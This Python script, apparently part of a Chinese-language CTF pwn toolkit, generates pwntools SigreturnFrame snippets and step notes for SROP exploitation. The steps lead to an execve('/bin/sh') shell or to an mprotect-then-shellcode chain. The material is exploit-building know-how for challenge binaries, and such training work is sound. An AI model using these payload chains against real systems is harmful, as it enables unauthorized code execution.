#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""srop_template.py — SROP（Sigreturn-Oriented Programming）帧模板：没 pop rax 时用 rt_sigreturn 一次设置全部寄存器（CTFkit · Pwn 原创 · 第 20 轮）

题目没有 `pop rax; ret`、又只有 `syscall; ret`：发一个 `rax=15` 的 rt_sigreturn 系统调用，内核会把栈上 248 字节的 SigreturnFrame
全部恢复成寄存器（rax/rdi/rsi/rdx/rsp/rip 全由你定），然后用 execve(59) 或 mprotect(10)+read(0) 拿 shell。
本工具只做「帧构造模板」：按你给的寄存器值生成 pwntools 代码片段 + 寄存器表；--syscall-gadget 给了就顺带把触发方式写进步骤。

用法示例：
    python scripts/pwn/srop_template.py --rax 59 --rdi 0x404060 --rsi 0 --rdx 0 --rip 0x401100 --rsp 0x404800 --syscall-gadget 0x40102e
    python scripts/pwn/srop_template.py --rax 15 --json
"""
import argparse
import json
import sys

FIELDS = [("uc_flags", "0"), ("&uc", "0"), ("uc_stack.ss_sp", "0"), ("uc_stack.ss_flags", "0"), ("uc_stack.ss_size", "0"),
          ("r8", "0"), ("r9", "0"), ("r10", "0"), ("r11", "0"), ("r12", "0"), ("r13", "0"), ("r14", "0"), ("r15", "0"),
          ("rdi", "0"), ("rsi", "0"), ("rbp", "0"), ("rbx", "0"), ("rdx", "0"), ("rax", "59"), ("rcx", "0"),
          ("rsp", "0"), ("rip", "0"), ("eflags", "0"), ("cs", "0x33"), ("gs", "0"), ("fs", "0"),
          ("ss", "0x2b"), ("err", "0"), ("trapno", "0"), ("oldmask", "0"), ("cr2", "0"), ("fpstate", "0"),
          ("__reserved1", "0")]


def norm(v: str):
    t = (v or "").strip()
    if not t:
        return "0"
    return t


def main():
    ap = argparse.ArgumentParser(description="SROP 帧模板：生成 pwntools SigreturnFrame 构造片段（rt_sigreturn，248 字节帧）",
                                 epilog="示例: srop_template.py --rax 59 --rdi 0x404060 --rsi 0 --rdx 0 --rip 0x401100 --rsp 0x404800 --json")
    ap.add_argument("--rax", default="59", help="系统调用号（59=execve，15=rt_sigreturn，10=mprotect，0=read）")
    ap.add_argument("--rdi", default="", help="rdi（execve：binsh 地址；mprotect：页对齐地址）")
    ap.add_argument("--rsi", default="", help="rsi")
    ap.add_argument("--rdx", default="", help="rdx")
    ap.add_argument("--rip", default="", help="执行 syscall 的地址（如 syscall; ret 的地址）")
    ap.add_argument("--rsp", default="", help="用户栈地址（可选）")
    ap.add_argument("--syscall-gadget", default="", help="syscall; ret gadget 地址（用于生成触发步骤）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    vals = {"rax": norm(a.rax), "rdi": norm(a.rdi), "rsi": norm(a.rsi), "rdx": norm(a.rdx), "rip": norm(a.rip), "rsp": norm(a.rsp)}
    fields = [{"reg": k, "value": vals.get(k, d) if k in vals else d} for k, d in FIELDS]
    snippet_lines = [
        "from pwn import *",
        "context.arch = 'amd64'",
        "frame = SigreturnFrame()",
        "frame.rax = %s      # syscall 号" % vals["rax"],
        "frame.rdi = %s" % vals["rdi"],
        "frame.rsi = %s" % vals["rsi"],
        "frame.rdx = %s" % vals["rdx"],
        "frame.rsp = %s" % vals["rsp"],
        "frame.rip = %s      # syscall; ret 的地址" % vals["rip"],
        "payload = %s + bytes(frame)  # 栈上先放触发 rt_sigreturn 的 syscall 返回地址，紧跟 248 字节帧" % ("p64(%s)" % a.syscall_gadget if a.syscall_gadget else "p64(<syscall; ret 地址>)"),
    ]
    steps = ["1) 先触发一次 read(0, writable, 15) 或直接利用现成的 rax=15：把 rax 置成 15 后执行 syscall; ret（rt_sigreturn）",
             "2) 栈顶紧跟 248 字节的 SigreturnFrame（下面字段按 pwntools 顺序排）",
             "3) 内核恢复寄存器后，rip 指向 %s，rax=%s → 执行对应系统调用" % (vals["rip"], vals["rax"])]
    if vals["rax"] == "59":
        steps.append("4) rax=59=execve：rdi 放 \"/bin/sh\" 字符串地址（通常先 read 进 bss），rsi=rdx=0 → 拿 shell")
    elif vals["rax"] == "10":
        steps.append("4) rax=10=mprotect：rdi=页对齐地址，rsi=长度，rdx=7(RWX) → 把 bss 变可执行，再 ret2shellcode")
    notes = ["pwntools 的 amd64 SigreturnFrame 固定 248 字节（0xf8）；手工拼时不要乱加对齐字节",
             "触发 rt_sigreturn 之后栈指针由 frame.rsp 决定：如果想继续 ROP，让 frame.rsp 指向下一段链"]
    if not a.syscall_gadget:
        notes.append("没给 --syscall-gadget：payload 里 <syscall; ret 地址> 记得换成实际 gadget（gadget_scan 可找）")
    log = ["[SROP 帧模板] rax=%s rdi=%s rsi=%s rdx=%s rip=%s rsp=%s（帧 248 字节）" % (vals["rax"], vals["rdi"], vals["rsi"], vals["rdx"], vals["rip"], vals["rsp"])]
    for s in steps:
        log.append("  " + s)
    for n in notes:
        log.append("  [注意] " + n)
    log.append("  --- pwntools 片段 ---")
    log.extend("  " + ln for ln in snippet_lines)
    payload = {"ok": True, "frame_size": 248, "fields": fields, "pwntools_snippet": "\n".join(snippet_lines),
               "steps": steps, "notes": notes, "values": vals}
    print(json.dumps(payload, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())